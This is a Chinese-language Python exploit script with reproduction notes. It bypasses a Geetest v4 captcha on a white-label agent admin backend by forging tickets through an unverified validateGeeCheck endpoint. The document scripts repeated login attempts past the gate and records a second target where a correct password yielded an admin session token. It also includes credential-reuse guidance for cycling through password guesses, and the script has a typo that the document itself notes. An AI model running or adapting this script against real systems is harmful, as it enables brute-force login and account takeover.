#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
代理后台（agent_h5 / agentweb 同构）极验 v4 登录闸门绕过 PoC
------------------------------------------------------------------
原理
  未认证接口 /agent/api/v1/member/validateGeeCheck 不对极验报文做真实验签：
  任意伪造 lot_number + 假 captcha_output/pass_token 都返回
      {"status_code":6000,"data":{"result":"success","reason":"validate control status"}}
  并以 lot_number 为键把"通过"写入服务端快速验证存储。
  随后 login 把该 lot_number 当 codeId 提交，即越验证码防护验证闸门进入口令校验分支
  （错误口令返回 22001「用户名或密码错误」；无/空/随机 codeId 则 6008「快速验证已失效」）。

票据属性（实测）
  · 一次性消费：同一 codeId 重放 → 6008
  · 不绑定账号：不存在用户名 + 新票 + 错误口令 → 22001
  · 按主机隔离：A 主机铸的票在 B 主机用 → 6008

前置条件
  1) 目标使用 AES-256-CBC 私密信道：
       POST https://<HOST>/xxxx/<base64(AES(时间戳 + path))>
       body   = base64(AES(JSON))
  2) key/iv 从前端 bundle 反混淆或抓包得到；key 同时作为 X-Api-XXX 明文头发送
  3) 公共头 X-API-SITE / X-API-CLIENT 取前端配置（h5 与 web 各一套）
  4) 不需要任何登录态/凭据

依赖：pip install pycryptodome requests
注意：仅用于授权测试；正确凭据的登录验证请遵守任务边界。
"""

import argparse
import base64
import hashlib
import json
import secrets
import time
import urllib3

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

urllib3.disable_warnings()

# ============================== 目标配置 ==============================
HOST    = "https://<AGENT_HOST>"        # 代理 h5 站或 web 站
SITE_ID = "<X-API-SITE>"                # 前端配置里的站点 id（示例值 9037）
CLIENT  = "agent_h5"                    # 或 "agentweb"
API_KEY = "<REDACTED>"                  # = X-Api-XXX 头明文值，从前端 bundle / 抓包取
API_IV  = "<REDACTED>"                  # 16 字节 IV，从前端 bundle 取
CTX     = "/xxxx"                       # 加密请求的路径前缀
# =====================================================================

SERVICE  = "member"                     # 业务命名空间
VERIFY   = f"/agent/api/v1/{SERVICE}/validateGeeCheck"
LOGIN    = f"/agent/api/v1/{SERVICE}/login"


def _cipher():
    return AES.new(API_KEY.encode("utf-8")[:32], AES.MODE_CBC, API_IV.encode("utf-8")[:16])


def aes_b64(raw: bytes) -> str:
    return base64.b64encode(_cipher().encrypt(pad(raw, 16))).decode()


def path_token(path: str) -> str:
    # 服务端用 时间戳+path 作为明文做路径票据；时钟要准
    return aes_b64(f"{int(time.time())}{path}".encode())


def call(path: str, obj: dict) -> requests.Response:
    headers = {
        "X-Api-XXX": API_KEY,
        "X-API-SITE": SITE_ID,
        "X-API-CLIENT": CLIENT,
        "JMPT": "1",
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0",
    }
    body = aes_b64(json.exports(obj, separators=(",", ":")).encode())
    return requests.post(f"{HOST}{CTX}/{path_token(path)}", headers=headers,
                         data=body, timeout=20, verify=False)


def mint_ticket() -> str | None:
    """零凭据铸一张"极验已通过"票据，返回 lot_number(=登录用的 codeId)。"""
    lot = secrets.token_hex(16)
    payload = {
        "lot_number": lot,
        "captcha_output": base64.b64encode(b"fake").decode(),  # ZmFrZQ==
        "pass_token": "0" * 32,
        "gen_time": str(int(time.time())),
    }
    r = call(VERIFY, payload)
    try:
        j = r.json()
    except Exception:
        print("[!] validateGeeCheck 非 JSON:", r.status_code, r.text[:200])
        return None
    ok = j.get("status_code") == 6000 and (j.get("data") or {}).get("result") == "success"
    print("[*] mint:", j.get("status_code"), (j.get("data") or {}).get("result"), "lot=", lot)
    return lot if ok else None


def try_login(username: str, password: str) -> dict | None:
    """每次尝试都重新铸票；口令字段 = md5(明文) 的小写 hex。"""
    code_id = mint_ticket()
    if not code_id:
        print("[!] 未铸到票：目标可能已接真实验签，或协议常量取错")
        return None
    md5_pwd = hashlib.md5(password.encode()).hexdigest()
    payload = {
        "username": username,
        "password": md5_pwd,
        "oldPassword": md5_pwd,
        "isValidate": 0,          # 保持 0：1 会切换校验通道
        "codeId": code_id,
    }
    r = call(LOGIN, payload)
    try:
        j = r.json()
    except Exception:
        print("[!] login 非 JSON:", r.status_code, r.text[:200])
        return None
    sc = j.get("status_code")
    if sc == 22001:
        print(f"[+] 闸门已绕过（进入口令校验）: {username}:{password} -> 22001 口令错误")
    elif sc == 6000 and (j.get("data") or {}).get("token"):
        print(f"[!!] 登录成功: {username}:{password} token={(j['data'].get('token') or '')[:24]}...")
    elif sc == 6008:
        print("[-] 仍被闸门拦下 6008：票据无效/已被消费/主机不符/协议常量错")
    else:
        print("[?]", sc, j.get("message"))
    return j


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--user", required=True)
    ap.add_argument("--pass", dest="password", required=True)
    a = ap.parse_args()
    try_login(a.user, a.password)


if __name__ == "__main__":
    main()


# ============================== 手工复现 / 判据 ==============================
# 1) 铸票（伪造报文即判过）：
#    POST /xxxx/<b64(ts+"/agent/api/v1/member/validateGeeCheck")>
#    {"lot_number":"<32位随机hex>","captcha_output":"ZmFrZQ==",
#     "pass_token":"00000000000000000000000000000000","gen_time":"<当前unix秒>"}
#    -> {"status_code":6000,"message":"查询成功",
#        "data":{"result":"success","reason":"validate control status",
#                "captcha_args":{...全空...}}}
#
# 2) 登录（codeId 用上一步 lot_number，口令故意错）：
#    POST /xxxx/<b64(ts+"/agent/api/v1/member/login")>
#    {"username":"<任意>","password":"md5(<错口令>)","oldPassword":"md5(<同>)",
#     "isValidate":0,"codeId":"<上一步lot_number>"}
#    -> {"status_code":22001,"message":"用户名或密码错误，请重新输入"}   <- 闸门已放行
#
# 3) 对照（必须做，排除偶发差异）：
#    codeId="" / 随机32hex / 整个字段缺省  -> {"status_code":6008,
#                                            "message":"快速验证已失效，请刷新重试"}
#
# 4) 绑定强度：
#    不存在用户名 + 错口令 + 新票        -> 22001（不绑定账号）
#    同一 codeId 重放                    -> 6008（一次性）
#    A 主机铸票在 B 主机使用             -> 6008（主机隔离）
#
# 5) 常见失败原因：
#    · 本机时钟与服务器偏差大 -> 路径票据解密失败（校验 NTP）
#    · key/iv 取错（h5 与 web 可能各一套）
#    · 路径前缀/路由写错（必须精确到 /agent/api/v1/member/...）
#    · 复用已消费的 codeId
#    · isValidate=1（切换校验通道，即使有效票也回 6008）


# ==================== 目标档案 · 第二批实测（task#17 / finding 547） ====================
# 同一白标代码族的另一业务 vhost 复现，结论与上面完全一致，并额外走通
# 「正确口令 -> 登录成功 -> 签发代理后台 token」这一段。
#
# 该目标常量（按脱敏规范只写形状，实际从前端 bundle / 抓包取）
#   HOST    = https://<AGENT_VHOST>
#   SITE_ID = 9037                     # X-API-SITE
#   CLIENT  = agent_h5                 # X-API-CLIENT（换成 agentweb 打 validateGeeCheck -> 6008「平台类型错误」）
#   API_KEY = <REDACTED>               # 32 字节，与 X-Api-XXX 明文头同值
#   API_IV  = <REDACTED>               # 16 字节
#   CTX     = /xxxx
#
# 请求 / 判据（原样记录）
#   1) 铸票：POST /xxxx/<b64(AES(ts+"/agent/api/v1/member/validateGeeCheck"))>
#      headers: X-API-SITE: 9037   X-API-CLIENT: agent_h5   X-API-XXX: <key>   Content-Type: application/json
#      body(b64 AES):
#        {"lot_number":"cccc1111cccc1111cccc1111cccc1111","captcha_output":"ZmFrZQ==",
#         "pass_token":"00000000000000000000000000000000","gen_time":"<now>"}
#      -> HTTP/2 200 {"status_code":6000,"message":"查询成功",
#                     "data":{"result":"success","reason":"validate control status",...}}
#   2) 闸门放行：登录带 codeId=<上一步 lot_number>，口令故意写错
#      body {"username":"<任意>","password":"<md5(错口令)>","oldPassword":"<同>","isValidate":0,"codeId":"<lot>"}
#      -> 200 {"status_code":22001,"message":"用户名或密码错误，请重新输入"}    <- 已进入口令校验分支
#      若未绕过应为 6008「快速验证已失效，请刷新重试」
#   3) 正确口令：每次重新铸票（一次性），username=目标代理账号，password=md5(明文)
#      -> HTTP/2 200 {"status_code":6000,"message":"登录成功",
#                     "data":{"id":<uid>,"teamId":<tid>,"agentStatus":1,"token":"<REDACTED>",...}}
#      判据：data.token 非空即取得代理后台会话；带该 token 调 /agent/api/v1/member/list
#      返回参数错误而非 6001，说明 token 被接受（本次未继续取数据面）
#   4) 同目标阴性对照（排除"本来就不要验证码"）：
#      · /site/api/v1/user/login 同账号 -> 持续 6022/6008，说明该面验证码闸门仍生效，
#        绕过只在 agent 面成立
#      · validateGeeCheck 用 X-API-CLIENT: agentweb -> 6008「平台类型错误」，
#        说明 CLIENT 必须与站点配置匹配
#
# 复用要点（凭据复用 / 口令强度验证）
#   · 每次口令尝试前先铸一张新票（票据一次性，重放 6008），成本 = 每次 1 个未认证请求；
#   · 22001 = 闸门已过但口令错 -> 继续下一组；6000+token = 命中；
#   · 6008 = 票无效（时钟偏差 / 已消费 / 主机不符 / CLIENT 不符）；
#   · 原文脚本 call() 里 json.exports 为笔误，应改 json.dumps(obj, separators=(",",":")) 后再编码。
#
# 失败常见原因：本机时钟与服务器偏差（路径票据含 unix 秒）；key/iv 取错；
# 路径前缀或 /agent/api/v1/member/... 写错；复用已消费 codeId；isValidate=1 切换通道。
